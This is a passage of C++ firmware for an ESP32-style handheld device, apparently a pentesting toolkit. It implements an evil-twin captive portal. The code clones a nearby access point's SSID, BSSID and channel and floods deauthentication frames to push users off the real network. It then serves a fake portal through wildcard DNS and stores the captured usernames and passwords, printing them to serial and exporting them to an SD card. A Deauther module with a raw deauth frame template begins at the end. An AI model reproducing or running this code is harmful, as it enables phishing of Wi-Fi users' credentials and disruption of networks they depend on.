  s_cloneLastRenderedSel = -1;
  s_cloneLastPrevEn = false;
  s_cloneLastNextEn = false;
}

static void cpCloneDrawListHeader(int count, int page, int totalPages) {
  const int headerY = cpCloneHeaderY();
  tft.setTextColor(UI_TEXT, FEATURE_BG);
  tft.setCursor(8, headerY);
  tft.print("Clone Access Point");
  tft.setTextColor(WHITE, FEATURE_BG);
  tft.setCursor(8, headerY + 12);
  tft.printf("Found %d network%s", count, count == 1 ? "" : "s");
  tft.setTextColor(UI_TEXT, FEATURE_BG);
  tft.setCursor(170, headerY);
  tft.printf("%d/%d", page + 1, totalPages);
}

static void cpCloneDrawListHint() {
  tft.setTextColor(UI_TEXT, FEATURE_BG);
  tft.setCursor(8, wifiListBottomY() - CP_CLONE_HINT_H);
  tft.print("Tap row or Pick to clone");
}

static void cpCloneDrawRow(int displayNum, const String& ssid, int rssi, int ch,
                           uint8_t auth, int y, bool selected) {
  char ssidBuf[16];
  if (ssid.length() == 0) {
    strncpy(ssidBuf, "<hidden>", sizeof(ssidBuf));
  } else {
    strncpy(ssidBuf, ssid.c_str(), 11);
    ssidBuf[11] = '\0';
    if (ssid.length() > 11) {
      strcat(ssidBuf, "...");
    }
  }

  const char* enc = (auth == WIFI_AUTH_OPEN) ? "OPEN" : "WPA2";
  char buf[64];
  snprintf(buf, sizeof(buf), "%02d:%-11s %s %3d Ch%d %s",
           displayNum, ssidBuf, (ch >= 32 ? "5G" : "2.4G"), rssi, ch, enc);

  tft.fillRect(0, y, tft.width(), CP_CLONE_ROW_H, TFT_BLACK);
  tft.setCursor(2, y);
  tft.setTextColor(selected ? FEATURE_TEXT : FEATURE_BG, FEATURE_BG);
  tft.print(selected ? ">" : " ");
  tft.setCursor(10, y);
  const bool openNet = (auth == WIFI_AUTH_OPEN);
  tft.setTextColor(selected ? FEATURE_TEXT : (openNet ? FEATURE_TEXT : WHITE), FEATURE_BG);
  tft.println(buf);
}

static void cpCloneDrawRowAt(int rowIdx, int sortedIdx, const int* idx, int y, bool selected) {
  const int real = idx[sortedIdx];
  cpCloneDrawRow(rowIdx + 1, WiFi.SSID(real), WiFi.RSSI(real), WiFi.channel(real),
                 WiFi.encryptionType(real), y, selected);
}

static void cpCloneDrawNetworkList(int count, const int* idx, int selectedIdx, bool forceFull) {
  const int rowsPerPage = cpCloneRowsPerPage();
  const int page = selectedIdx / rowsPerPage;
  const int totalPages = max(1, (count + rowsPerPage - 1) / rowsPerPage);
  const int start = page * rowsPerPage;
  const int end = min(start + rowsPerPage, count);
  const int firstRowY = cpCloneFirstRowY();

  const bool pageChanged = (page != s_cloneLastRenderedPage);
  const bool needFull = forceFull || pageChanged || s_cloneLastRenderedSel < 0;

  if (needFull) {
    tft.drawFastHLine(0, 19, tft.width(), UI_LINE);
    wifiClearBody(TFT_BLACK);
    tft.setTextSize(1);
    cpCloneDrawListHeader(count, page, totalPages);

    int y = firstRowY;
    for (int row = start; row < end && y + CP_CLONE_ROW_H <= cpCloneListAreaBottom(); row++) {
      cpCloneDrawRowAt(row, row, idx, y, row == selectedIdx);
      y += CP_CLONE_ROW_H;
    }
    cpCloneDrawListHint();
    s_cloneLastRenderedPage = page;
    s_cloneLastRenderedSel = selectedIdx;
    return;
  }

  if (s_cloneLastRenderedSel != selectedIdx) {
    const int prev = s_cloneLastRenderedSel;
    const int now = selectedIdx;

    if (prev >= start && prev < end) {
      const int y = firstRowY + (prev - start) * CP_CLONE_ROW_H;
      cpCloneDrawRowAt(prev, prev, idx, y, false);
    }
    if (now >= start && now < end) {
      const int y = firstRowY + (now - start) * CP_CLONE_ROW_H;
      cpCloneDrawRowAt(now, now, idx, y, true);
    }
    s_cloneLastRenderedSel = selectedIdx;
  }
}

static void cpCloneDrawScanning() {
  cpDrawCloneFrame("Scanning...", "Looking for nearby APs");
  loading(40, GREEN /* Mark 1.28: was 110x10=1.1s blocking before scan */, 0, 0, 1, true) /* Mark 1.23 animated skull, no 3s freeze */;
}

static void cpCloneDrawEmpty() {
  cpDrawCloneFrame("No networks found", "Press Scan to retry or Back to cancel");
}

static void cpCloneEndUi() {
  s_cloneUiActive = false;
  s_clonePickMode = false;
  cpCloneResetListRenderState();
  cportalUpdateNavLabels();
}

static void cpCloneWaitNavRelease() {
  while (isButtonPressed(BTN_UP) || isButtonPressed(BTN_DOWN) || isButtonPressed(BTN_RIGHT)) {
    delay(10);
  }
  delay(cportalDebounceMs);
}

static void cportalWaitButtonRelease(int pin) {
  while (isButtonPressed(pin)) {
    delay(10);
  }
  delay(cportalDebounceMs);
}

static CpCloneAction cpCloneWaitInput(bool prevEnabled, bool nextEnabled, bool pickMode,
                                      int& tx, int& ty) {
  tx = ty = -1;
  while (true) {
    if (feature_exit_requested || featureExitButtonPressed()) {
      feature_exit_requested = true;
      return CpCloneAction::Exit;
    }

    if (featureHasTouchNavBar()) {
      maintainTouchNavBar();
      tft.drawFastHLine(0, 19, tft.width(), UI_LINE);
      if (isButtonPressedEdge(BTN_LEFT)) {
        return CpCloneAction::Back;
      }
      if (isButtonPressedEdge(BTN_DOWN)) {
        if (pickMode) {
          if (nextEnabled) {
            return CpCloneAction::Next;
          }
        } else {
          return CpCloneAction::Rescan;
        }
      }
      if (isButtonPressedEdge(BTN_UP) && prevEnabled) {
        return CpCloneAction::Prev;
      }
      if (isButtonPressedEdge(BTN_RIGHT) && pickMode) {
        return CpCloneAction::Pick;
      }
      if (readTouchXY(tx, ty) && ty >= cpCloneFirstRowY() && ty < cpCloneListAreaBottom()) {
        delay(200);
        return CpCloneAction::ListTap;
      }
      delay(20);
      continue;
    }

    if (!readTouchXY(tx, ty)) {
      delay(10);
      continue;
    }
    delay(200);

    const int footerY = tft.height() - FeatureUI::FOOTER_H;
    if (ty >= footerY) {
      if (tx < 60) {
        return CpCloneAction::Back;
      }
      if (tx < 120) {
        return pickMode ? CpCloneAction::Pick : CpCloneAction::Rescan;
      }
      if (tx < 180 && prevEnabled) {
        return CpCloneAction::Prev;
      }
      if (tx >= 180 && nextEnabled) {
        return CpCloneAction::Next;
      }
      continue;
    }
    if (ty >= cpCloneFirstRowY() && ty < cpCloneListAreaBottom()) {
      return CpCloneAction::ListTap;
    }
  }
}

static void cpDrawCloneFooter(bool prevEnabled, bool nextEnabled, bool pickMode = false) {
  s_clonePrevEn = prevEnabled;
  s_cloneNextEn = nextEnabled;
  s_clonePickMode = pickMode;
  if (featureHasTouchNavBar()) {
    setTouchNavLabels("Back",
                      pickMode ? (nextEnabled ? "Next" : nullptr) : "Scan",
                      "Exit",
                      prevEnabled ? "Prev" : nullptr,
                      pickMode ? "Pick" : nullptr);
    redrawTouchButtonBar();
    return;
  }

  FeatureUI::drawFooterBg();

  FeatureUI::Button btns[4];

  FeatureUI::layoutFooter4(
    btns,
    "Back", FeatureUI::ButtonStyle::Secondary,
    pickMode ? "Pick" : "Scan", FeatureUI::ButtonStyle::Secondary,
    "Prev", FeatureUI::ButtonStyle::Secondary,
    "Next", FeatureUI::ButtonStyle::Secondary,
    false, false, !prevEnabled, !nextEnabled
  );

  for (int i = 0; i < 4; ++i) {
    FeatureUI::drawButtonRect(btns[i].x, btns[i].y, btns[i].w, btns[i].h,
                              btns[i].label, btns[i].style,
                              false, btns[i].disabled,
                              1);
  }
}

static bool cpCloneFillSelection(int sortedIdx, const int* idx, int count,
                                 String& outSsid, uint8_t& outChannel, uint8_t outBssid[6]) {
  if (sortedIdx < 0 || sortedIdx >= count) {
    return false;
  }
  const int real = idx[sortedIdx];
  outSsid = WiFi.SSID(real);
  outChannel = (uint8_t)WiFi.channel(real);
  memcpy(outBssid, WiFi.BSSID(real), 6);
  return true;
}

static bool cpCloneScanAndSelect(String& outSsid, uint8_t& outChannel, uint8_t outBssid[6]) {
  const int MAX_RESULTS = 40;

  s_cloneUiActive = true;
  cportalUpdateNavLabels();

  while (true) {
    cpCloneDrawScanning();

    // Mark 1.33 async scan: Exit stays alive, no 6-11 s freeze.
    int n = -1;
    if (wifiAsyncScanBegin("CaptiveClone")) {
      while ((n = wifiAsyncScanPoll("CaptiveClone")) == -2) {
        if (feature_exit_requested || featureExitButtonPressed()) {
          wifiAsyncScanAbort("CaptiveClone");
          feature_exit_requested = true;
          cpCloneEndUi();
          return false;
        }
        maintainTouchNavBar();
        delay(20);
      }
    }
    if (n <= 0) {
      cpCloneDrawEmpty();
      cpDrawCloneFooter(false, false, false);
      if (n < 0) wifiShowRadioError("Captive Portal", "STA scan"); // reaudit 25 last

      int tx = 0;
      int ty = 0;
      const CpCloneAction action = cpCloneWaitInput(false, false, false, tx, ty);
      if (action == CpCloneAction::Exit || action == CpCloneAction::Back) {
        cpCloneEndUi();
        return false;
      }
      if (action == CpCloneAction::Rescan) {
        continue;
      }
      continue;
    }

    int count = min(n, MAX_RESULTS);
    int idx[MAX_RESULTS];
    for (int i = 0; i < count; i++) idx[i] = i;

    for (int i = 0; i < count - 1; i++) {
      int best = i;
      for (int j = i + 1; j < count; j++) {
        if (WiFi.RSSI(idx[j]) > WiFi.RSSI(idx[best])) best = j;
      }
      if (best != i) {
        int tmp = idx[i];
        idx[i] = idx[best];
        idx[best] = tmp;
      }
    }

    int selectedIdx = 0;
    cpCloneResetListRenderState();
    bool listFullRedraw = true;
    while (true) {
      const bool prevEnabled = selectedIdx > 0;
      const bool nextEnabled = selectedIdx < count - 1;
      cpCloneDrawNetworkList(count, idx, selectedIdx, listFullRedraw);
      if (listFullRedraw || prevEnabled != s_cloneLastPrevEn || nextEnabled != s_cloneLastNextEn) {
        cpDrawCloneFooter(prevEnabled, nextEnabled, true);
        s_cloneLastPrevEn = prevEnabled;
        s_cloneLastNextEn = nextEnabled;
      }
      listFullRedraw = false;

      int tx = 0;
      int ty = 0;
      const CpCloneAction action = cpCloneWaitInput(prevEnabled, nextEnabled, true, tx, ty);
      if (action == CpCloneAction::Exit || action == CpCloneAction::Back) {
        cpCloneEndUi();
        return false;
      }
      if (action == CpCloneAction::Pick) {
        if (cpCloneFillSelection(selectedIdx, idx, count, outSsid, outChannel, outBssid)) {
          cpCloneEndUi();
          return true;
        }
        continue;
      }
      if (action == CpCloneAction::Prev && prevEnabled) {
        selectedIdx--;
        cpCloneWaitNavRelease();
        continue;
      }
      if (action == CpCloneAction::Next && nextEnabled) {
        selectedIdx++;
        cpCloneWaitNavRelease();
        continue;
      }
      if (action == CpCloneAction::ListTap) {
        const int rowsPerPage = cpCloneRowsPerPage();
        const int page = selectedIdx / rowsPerPage;
        const int start = page * rowsPerPage;
        const int firstRowY = cpCloneFirstRowY();
        const int clickedOffset = (ty - firstRowY) / CP_CLONE_ROW_H;
        const int absoluteRow = start + clickedOffset;
        if (absoluteRow >= start && absoluteRow < min(start + rowsPerPage, count)) {
          selectedIdx = absoluteRow;
          if (cpCloneFillSelection(selectedIdx, idx, count, outSsid, outChannel, outBssid)) {
            cpCloneEndUi();
            return true;
          }
        }
      }
    }
  }
}

static void cpCloneExistingAPFlow() {
  bool wasActive = attackActive;
  if (attackActive) stopAttack();

  if (!wifiModeChecked(WIFI_STA, "CaptiveClone")) {
    if (wasActive) startAttack();
    drawMainMenu(); // reaudit 25 draw first, error last
    wifiShowRadioError("Captive Portal", "STA mode");
    return;
  }
  WiFi.disconnect(true);
  delay(100);

  String chosen;
  uint8_t ch = 1;
  uint8_t bssid[6] = {0};
  bool ok = cpCloneScanAndSelect(chosen, ch, bssid);
  WiFi.scanDelete();

  if (!ok) {
    if (wasActive) startAttack();
    drawMainMenu();
    return;
  }

  ap_channel = (ch == 0 ? 1 : ch);
  saveSSID(chosen);
  Serial.printf("[CP] Cloned AP: SSID='%s' CH=%u\n", custom_ssid, (unsigned)ap_channel);

  memset(&cp_target_ap, 0, sizeof(cp_target_ap));
  strcpy((char*)cp_target_ap.ssid, chosen.c_str());
  memcpy(cp_target_ap.bssid, bssid, 6);
  cp_target_ap.primary = ap_channel;

  cpStartDeauth(chosen, bssid, ap_channel);

  delay(500);

  startAttack();
  drawMainMenu();
}

static void cpEditSsid() {
  OnScreenKeyboardConfig cfg;
  cfg.titleLine1      = "[!] Set the SSID that your AP will use";
  cfg.titleLine2      = "captive portal. ^ caps, # sym";
  osKeyboardUseStandardLayout(cfg);
  cfg.maxLen          = 31;
  cfg.shuffleNames    = seriesSSIDs;
  cfg.shuffleCount    = numSeriesSSIDs;
  cfg.buttonsY        = 195;
  cfg.backLabel       = "Back";
  cfg.middleLabel     = "Shuffle";
  cfg.okLabel         = "OK";
  cfg.enableShuffle   = true;
  cfg.requireNonEmpty = true;
  cfg.emptyErrorMsg   = "SSID cannot be empty!";

  OnScreenKeyboardResult r = showOnScreenKeyboard(cfg, inputSSID);
  if (r.accepted && r.text.length() > 0) {
    inputSSID = r.text;
    saveSSID(inputSSID);
  }
  drawMainMenu();
}

void drawMainMenu() {
  currentScreen = MAIN_MENU;
  cportalUpdateNavLabels();

  tft.setTextSize(1);
  wifiClearBody(TFT_BLACK);

  displayPrint("Current SSID:", UI_TEXT, false);
  displayPrint(custom_ssid, WHITE, false);
  displayPrint("...", UI_TEXT, false);

  displayPrint("Channel: " + String(ap_channel), UI_TEXT, false);
  displayPrint(attackActive ? "Status: Active" : "Status: Inactive", UI_TEXT, false);
  if (cp_deauth_active) {
    char buf[32];
    snprintf(buf, sizeof(buf), "Evil Twin: %u pkts", (unsigned)cp_deauth_packet_count);
    displayPrint(buf, UI_WARN, false);
  }
}

void drawCredList() {
  cportalUpdateNavLabels();
  wifiClearBody(TFT_BLACK);
  tft.setTextColor(UI_TEXT, FEATURE_BG);
  tft.setTextSize(1);
  tft.setCursor(0, 50);
  tft.println("Credentials List:");

  tft.setCursor(0, 70);
  tft.print("User");
  tft.setCursor(80, 70);
  tft.print("Pass");
  tft.setCursor(160, 70);
  tft.print("SSID");
  tft.drawFastHLine(0, 80, 245, UI_LINE);

  int count = EEPROM.read(COUNT_ADDR); if (count > MAX_CREDS) count = MAX_CREDS; // Mark 1.30 clamp corrupt count
  Serial.printf("Reading %d credentials from EEPROM\n", count);

  int startIdx = credPage * kCredRowsPerPage;
  int yOffset = 90;

  if (count == 0) {
    tft.setCursor(0, yOffset);
    tft.println("No credentials");
    Serial.println("No credentials found");
  } else {
    for (int i = startIdx; i < min(count, startIdx + kCredRowsPerPage); i++) {
      Credential cred;
      EEPROM.get(CRED_ADDR + (i * CRED_SIZE), cred);
      Serial.printf("Credential %d at address %d: User=%s, Pass=%s, SSID=%s\n",
                    i, CRED_ADDR + (i * CRED_SIZE), cred.username, cred.password, cred.ssid);

      tft.setTextColor(WHITE, FEATURE_BG);
      tft.setCursor(0, yOffset);
      tft.println(cred.username);
      tft.setCursor(80, yOffset);
      tft.println(cred.password);
      tft.setCursor(160, yOffset);
      tft.println(cred.ssid);

      tft.setTextColor(UI_WARN, FEATURE_BG);
      tft.setCursor(223, yOffset - 1);
      tft.println("X");

      yOffset += 10;
    }
  }

  if (!featureHasTouchNavBar()) {
    const int buttonY = 290;
    tft.setTextColor(FEATURE_TEXT, FEATURE_BG);
    tft.setTextSize(1);
    tft.setTextDatum(MC_DATUM);

    tft.fillRoundRect(5, buttonY, 50, 20, 8, DARK_GRAY);
    tft.drawRoundRect(5, buttonY, 50, 20, 8, FEATURE_TEXT);
    tft.drawString("Back", 30, buttonY + 10);

    tft.fillRoundRect(65, buttonY, 50, 20, 8, DARK_GRAY);
    tft.drawRoundRect(65, buttonY, 50, 20, 8, FEATURE_TEXT);
    tft.drawString("Clear", 90, buttonY + 10);

    tft.fillRoundRect(125, buttonY, 50, 20, 8, DARK_GRAY);
    tft.drawRoundRect(125, buttonY, 50, 20, 8, FEATURE_TEXT);
    tft.drawString("Export", 150, buttonY + 10);

    if (credPage > 0) {
      tft.fillRoundRect(185, buttonY, 50, 20, 8, DARK_GRAY);
      tft.drawRoundRect(185, buttonY, 50, 20, 8, FEATURE_TEXT);
      tft.drawString("Prev", 210, buttonY + 10);
    } else if (count > (credPage + 1) * kCredRowsPerPage) {
      tft.fillRoundRect(185, buttonY, 50, 20, 8, DARK_GRAY);
      tft.drawRoundRect(185, buttonY, 50, 20, 8, FEATURE_TEXT);
      tft.drawString("Next", 210, buttonY + 10);
    }
  }
}

void stopAttack() {
  if (attackActive) {
    WiFi.softAPdisconnect(true);
    Serial.println("Access Point stopped");
    displayPrint("Access Point stopped", GREEN, false);

    dnsServer.stop();
    Serial.println("DNS server stopped");
    displayPrint("DNS server stopped", GREEN, false);

    server.close();
    Serial.println("Web server stopped");
    displayPrint("Web server stopped", GREEN, false);

    cpStopDeauth();

    attackActive = false;
    if (!s_cportalSuppressDraw) drawMainMenu(); // Mark 1.31 exit() is draw-free
  } else {
    Serial.println("Attack already inactive");
    displayPrint("Attack already inactive", GREEN, false);
  }
}

void startAttack() {
  if (!attackActive) {
    if (!wifiModeChecked(WIFI_AP, "CaptivePortal") ||
        !wifiSoftApChecked(custom_ssid, password, ap_channel, 0, 4, "CaptivePortal")) {
      attackActive = false; // Mark 1.33 never claim Active on a dead AP
      drawMainMenu();
      wifiShowRadioError("Captive Portal", "AP start");
      return;
    }
    soundPlay(SoundFx::ToggleOn);
    Serial.println("Access Point started");
    Serial.print("IP Address: ");
    Serial.println(WiFi.softAPIP());
    int ip = WiFi.softAPIP();
    displayPrint("Access Point started", GREEN, false);

    dnsServer.setErrorReplyCode(DNSReplyCode::NoError);
    dnsServer.start(DNS_PORT, "*", WiFi.softAPIP());
    Serial.println("DNS server started");
    displayPrint("DNS server started", GREEN, false);

    setupWebServer();
    server.begin();
    Serial.println("Web server started");
    displayPrint("Web server started", GREEN, false);

    attackActive = true;
    drawMainMenu();
  } else {
    Serial.println("Attack already active");
    displayPrint("Attack already active", GREEN, false);
  }
}

void handleMainMenu(int x, int y) {
  (void)x;
  (void)y;
}

void handleCredList(int x, int y) {
  int count = EEPROM.read(COUNT_ADDR); if (count > MAX_CREDS) count = MAX_CREDS; // Mark 1.30 clamp corrupt count
  int startIdx = credPage * kCredRowsPerPage;
  int yOffset = 80;

  for (int i = startIdx; i < min(count, startIdx + kCredRowsPerPage); i++) {
    if (x >= 220 && x <= 230 && y >= yOffset - 3 && y <= yOffset + 7) {
      Serial.println("Delete button pressed for credential " + String(i));
      deleteCredential(i);
      drawCredList();
      return;
    }
    yOffset += 10;
  }

  if (featureHasTouchNavBar()) {
    return;
  }

  const int buttonY = 290;

  if (x >= 5 && x <= 55 && y >= buttonY && y <= buttonY + 20) {
    Serial.println("Back button pressed");
    currentScreen = MAIN_MENU;
    drawMainMenu();
  }
  if (x >= 65 && x <= 115 && y >= buttonY && y <= buttonY + 20) {
    Serial.println("Clear All button pressed");
    clearAllCredentials();
    credPage = 0;
    drawCredList();
  }
  if (x >= 125 && x <= 175 && y >= buttonY && y <= buttonY + 20) {
    Serial.println("Export button pressed");
    int dumped = 0;
    if (cpDumpAllCredentialsToSD(&dumped)) {
      cpCredListStatus("Exported " + String(dumped) + " -> SD:/captive_portal/eeprom_dump.csv", UI_OK);
    } else {
      cpCredListStatus("Export failed: SD not ready", UI_WARN);
    }
  }
  if (credPage > 0 && x >= 185 && x <= 235 && y >= buttonY && y <= buttonY + 20) {
    Serial.println("Prev button pressed");
    credPage--;
    drawCredList();
  } else if (count > (credPage + 1) * kCredRowsPerPage && x >= 185 && x <= 235 && y >= buttonY && y <= buttonY + 20) {
    Serial.println("Next button pressed");
    credPage++;
    drawCredList();
  }
}

static bool uiDrawn = false;

void runUI() {
#define SCREEN_WIDTH  240
#define SCREENHEIGHT 320
#define STATUS_BAR_Y_OFFSET 20
#define STATUS_BAR_HEIGHT 16
#define ICON_SIZE 16
#define ICON_NUM 6

  static int iconX[ICON_NUM] = {90, 130, 170, 210, 50, 10};
  static int iconY = STATUS_BAR_Y_OFFSET;

  static const unsigned char* icons[ICON_NUM] = {
    bitmap_icon_dialog,
    bitmap_icon_list,
    bitmap_icon_antenna,
    bitmap_icon_power,
    bitmap_icon_wifi2,
    bitmap_icon_go_back
  };

  if (!uiDrawn) {
    tft.fillRect(0, STATUS_BAR_Y_OFFSET, SCREEN_WIDTH, STATUS_BAR_HEIGHT, DARK_GRAY);
    for (int i = 0; i < ICON_NUM; i++) {
      if (icons[i] != NULL) {
        tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, UI_ICON);
      }
    }
    tft.drawFastHLine(0, STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, SCREEN_WIDTH, UI_LINE);
    uiDrawn = true;
  }

  static unsigned long lastAnimationTime = 0;
  static int animationState = 0;
  static int activeIcon = -1;
  static unsigned long lastSpamTime = 0;

  switch (animationState) {
    case 0:
      break;

    case 1:
      if (millis() - lastAnimationTime >= 150) {
        tft.drawBitmap(iconX[activeIcon], iconY, icons[activeIcon], ICON_SIZE, ICON_SIZE, UI_ICON);
        animationState = 2;
        lastAnimationTime = millis();
      }
      break;

    case 2:
      if (millis() - lastAnimationTime >= 200) {
        animationState = 3;
        lastAnimationTime = millis();
      }
      break;

    case 3:
      switch (activeIcon) {
        case 0:
          cpEditSsid();
          animationState = 0;
          activeIcon = -1;
          break;
        case 1:
          currentScreen = CRED_LIST;
          credPage = 0;
          drawCredList();
          animationState = 0;
          activeIcon = -1;
          break;
        case 2:
          startAttack();
          animationState = 0;
          activeIcon = -1;
          break;
        case 3:
          stopAttack();
          animationState = 0;
          activeIcon = -1;
          break;

         case 4:
           cpCloneExistingAPFlow();
           animationState = 0;
           activeIcon = -1;
          break;

         case 5:
           feature_exit_requested = true;
           animationState = 0;
           activeIcon = -1;
          break;
      }
      break;

    case 4: break;
    case 5: break;
  }

  static unsigned long lastTouchCheck = 0;
  const unsigned long touchCheckInterval = 50;

  if (millis() - lastTouchCheck >= touchCheckInterval) {
    int x, y;
    if (feature_active && readTouchXY(x, y)) {
     if (currentScreen == CRED_LIST) {
      handleCredList(x, y);
    } else {
      handleMainMenu(x, y);
    }

      if (y > STATUS_BAR_Y_OFFSET && y < STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT) {
        for (int i = 0; i < ICON_NUM; i++) {
          if (x > iconX[i] && x < iconX[i] + ICON_SIZE) {
            if (icons[i] != NULL && animationState == 0) {

              if (i == 5) {
                feature_exit_requested = true;
              } else {

                tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_BLACK);
                animationState = 1;
                activeIcon = i;
                lastAnimationTime = millis();
              }
            }
            break;
          }
        }
      }
    }
    lastTouchCheck = millis();
  }
}

static void cportalUpdateNavLabels() {
  if (!featureHasTouchNavBar()) {
    return;
  }
  if (s_cloneUiActive) {
    setTouchNavLabels("Back",
                      s_clonePickMode ? (s_cloneNextEn ? "Next" : nullptr) : "Scan",
                      "Exit",
                      s_clonePrevEn ? "Prev" : nullptr,
                      s_clonePickMode ? "Pick" : nullptr);
  } else if (currentScreen == CRED_LIST) {
    const int count = min((int)EEPROM.read(COUNT_ADDR), (int)MAX_CREDS); // Mark 1.30 clamp
    const bool hasPrev = credPage > 0;
    const bool hasNext = count > (credPage + 1) * kCredRowsPerPage;
    setTouchNavLabels("Back", "Clear", "Exit", "Export", hasNext ? "Next" : (hasPrev ? "Prev" : nullptr));
  } else {
    setTouchNavLabels("SSID", "Creds", "Exit",
                      attackActive ? "Stop" : "Start", "Clone");
  }
  redrawTouchButtonBar();
}

static void cportalTeardown() {
  stopAttack();
  cpStopDeauth();
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
}

static void cportalHandleMainNavButtons() {
  if (currentScreen != MAIN_MENU || s_cloneUiActive) {
    return;
  }
  const uint32_t now = millis();
  if (now - cportalLastBtnMs < cportalDebounceMs) {
    return;
  }

  if (isButtonPressedEdge(BTN_LEFT)) {
    cpEditSsid();
    cportalLastBtnMs = now;
    cportalWaitButtonRelease(BTN_LEFT);
    return;
  }
  if (isButtonPressedEdge(BTN_DOWN)) {
    currentScreen = CRED_LIST;
    credPage = 0;
    drawCredList();
    cportalLastBtnMs = now;
    cportalWaitButtonRelease(BTN_DOWN);
    return;
  }
  if (isButtonPressedEdge(BTN_UP)) {
    if (attackActive) {
      stopAttack();
    } else {
      startAttack();
    }
    cportalLastBtnMs = now;
    cportalWaitButtonRelease(BTN_UP);
    return;
  }
  if (isButtonPressedEdge(BTN_RIGHT)) {
    cpCloneExistingAPFlow();
    cportalLastBtnMs = now;
    cportalWaitButtonRelease(BTN_RIGHT);
  }
}

static void cportalHandleCredNavButtons() {
  if (currentScreen != CRED_LIST) {
    return;
  }
  const uint32_t now = millis();
  if (now - cportalLastBtnMs < cportalDebounceMs) {
    return;
  }
  const int count = min((int)EEPROM.read(COUNT_ADDR), (int)MAX_CREDS); // Mark 1.30 clamp

  const bool hasPrev = credPage > 0;
  const bool hasNext = count > (credPage + 1) * kCredRowsPerPage;

  if (isButtonPressedEdge(BTN_LEFT)) {
    currentScreen = MAIN_MENU;
    drawMainMenu();
    cportalLastBtnMs = now;
    cportalWaitButtonRelease(BTN_LEFT);
    return;
  }
  if (isButtonPressedEdge(BTN_DOWN)) {
    clearAllCredentials();
    credPage = 0;
    drawCredList();
    cportalLastBtnMs = now;
    cportalWaitButtonRelease(BTN_DOWN);
    return;
  }
  if (isButtonPressedEdge(BTN_UP)) {
    int dumped = 0;
    if (cpDumpAllCredentialsToSD(&dumped)) {
      cpCredListStatus("Exported " + String(dumped) + " -> SD:/captive_portal/eeprom_dump.csv", UI_OK);
    } else {
      cpCredListStatus("Export failed: SD not ready", UI_WARN);
    }
    cportalLastBtnMs = now;
    cportalWaitButtonRelease(BTN_UP);
    return;
  }
  if (isButtonPressedEdge(BTN_RIGHT)) {
    if (hasNext) {
      credPage++;
      drawCredList();
    } else if (hasPrev) {
      credPage--;
      drawCredList();
    }
    cportalLastBtnMs = now;
    cportalWaitButtonRelease(BTN_RIGHT);
  }
}

void exit() { // Mark 1.31 central radio reset, draw-free
  s_cportalSuppressDraw = true;
  cportalTeardown();
  wifiRadioResetForMenu();
  s_cportalSuppressDraw = false;
  wifiFeatureLog("CaptivePortal", "exit");
}

void cportalSetup() {
  if (!wifiHeapGuardOk("CaptivePortal")) { feature_exit_requested = true; return; }
  pauseBackgroundRadioTasks();
  setTouchButtonInputEnabled(true);
  cportalUpdateNavLabels();
  featureClearContent(FEATURE_BG);

  uiDrawn = false;

  float currentBatteryVoltage = readBatteryVoltage();
  drawStatusBar(currentBatteryVoltage, true);
  redrawTouchButtonBar();
  runUI();

  EEPROM.begin(EEPROM_SIZE);
  int count = EEPROM.read(COUNT_ADDR); if (count > MAX_CREDS) count = MAX_CREDS; // Mark 1.30 clamp corrupt count
  if (count > MAX_CREDS || count < 0) {
    Serial.println("Invalid credential count, resetting to 0");
    EEPROM.write(COUNT_ADDR, 0);
    EEPROM.commit();
  }
  loadSSID();

  startAttack(); // draws main menu itself; reaudit 25: no second
                 // drawMainMenu() erasing a radio-error box
  setupTouchscreen();
  cportalUpdateNavLabels();
  redrawTouchButtonBar();
}

void cportalLoop() {

  if (feature_active && (feature_exit_requested || isButtonPressed(BTN_SELECT) || featureExitButtonPressed())) {
    cportalTeardown();
    feature_exit_requested = true;
    return;
  }

  maintainTouchNavBar();
  tft.drawFastHLine(0, 19, tft.width(), UI_LINE);

  cportalHandleMainNavButtons();
  cportalHandleCredNavButtons();
  updateStatusBar();
  runUI();

  if (attackActive) {
    dnsServer.processNextRequest();
    server.handleClient();

    unsigned long now = millis();
    if (cp_deauth_active && now - cp_last_deauth_time >= 50) {
      cpSendDeauthFrame();
      cp_last_deauth_time = now;
    }
  }
  delay(5); // Mark 1.33 idle yield (audit 32)
}

}  // namespace CaptivePortal

namespace Deauther {

#define SCREEN_WIDTH  240
#define SCREEN_HEIGHT 320

static unsigned long deautherLastButtonPress = 0;
static const unsigned long deautherDebounceTime = 200;

// Larger row height = easier touch selection.
static constexpr int LIST_HEADER_Y = 50;
static constexpr int LIST_FIRST_ROW_Y = LIST_HEADER_Y + 20;
static constexpr int LIST_ROW_H = 34;

static int deautherNetworksPerPage() {
  return max(1, (wifiListBottomY() - LIST_FIRST_ROW_Y) / LIST_ROW_H);
}

static void deautherUpdateNavLabels(bool onAttackScreen);
void drawScanScreen();
void drawAttackScreen();

uint8_t deauth_frame_default[26] = {
    0xC0, 0x00,
    0x00, 0x00,
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x00, 0x00,
    0x01, 0x00
};
uint8_t deauth_frame[sizeof(deauth_frame_default)];

uint32_t packet_count = 0;
uint32_t success_count = 0;
uint32_t consecutive_failures = 0;
bool attack_running = false;
wifi_ap_record_t selectedAp;
uint8_t selectedChannel;
int selected_ap_index = -1;
int network_count = 0;
wifi_ap_record_t *ap_list = nullptr;
bool scanning = false;
uint32_t last_packet_time = 0;
int current_page = 0;
int currentIndex = 0;

static void deautherUpdateNavLabels(bool onAttackScreen) {
  if (!featureHasTouchNavBar()) {
    return;
  }
  if (onAttackScreen) {
    setTouchNavLabels(attack_running ? "Stop" : "Start", nullptr, "Exit", nullptr, "Back");
  } else {
    setTouchNavLabels("Rescan", "Next", "Exit", "Prev", "View");
  }
  redrawTouchButtonBar();
}

static void deautherDrawApRow(int i, int y, bool isSel) {
  char buf[64];
  char ssid[16];
  strncpy(ssid, (char*)ap_list[i].ssid, 11);
  ssid[11] = '\0';
  if (strlen((char*)ap_list[i].ssid) > 11) {
    strcat(ssid, "...");
  }
  const char* enc = ap_list[i].authmode == WIFI_AUTH_OPEN ? "OPEN" : "WPA2";
  snprintf(buf, sizeof(buf), "%02d:%-11s %s %3d Ch%d %s",
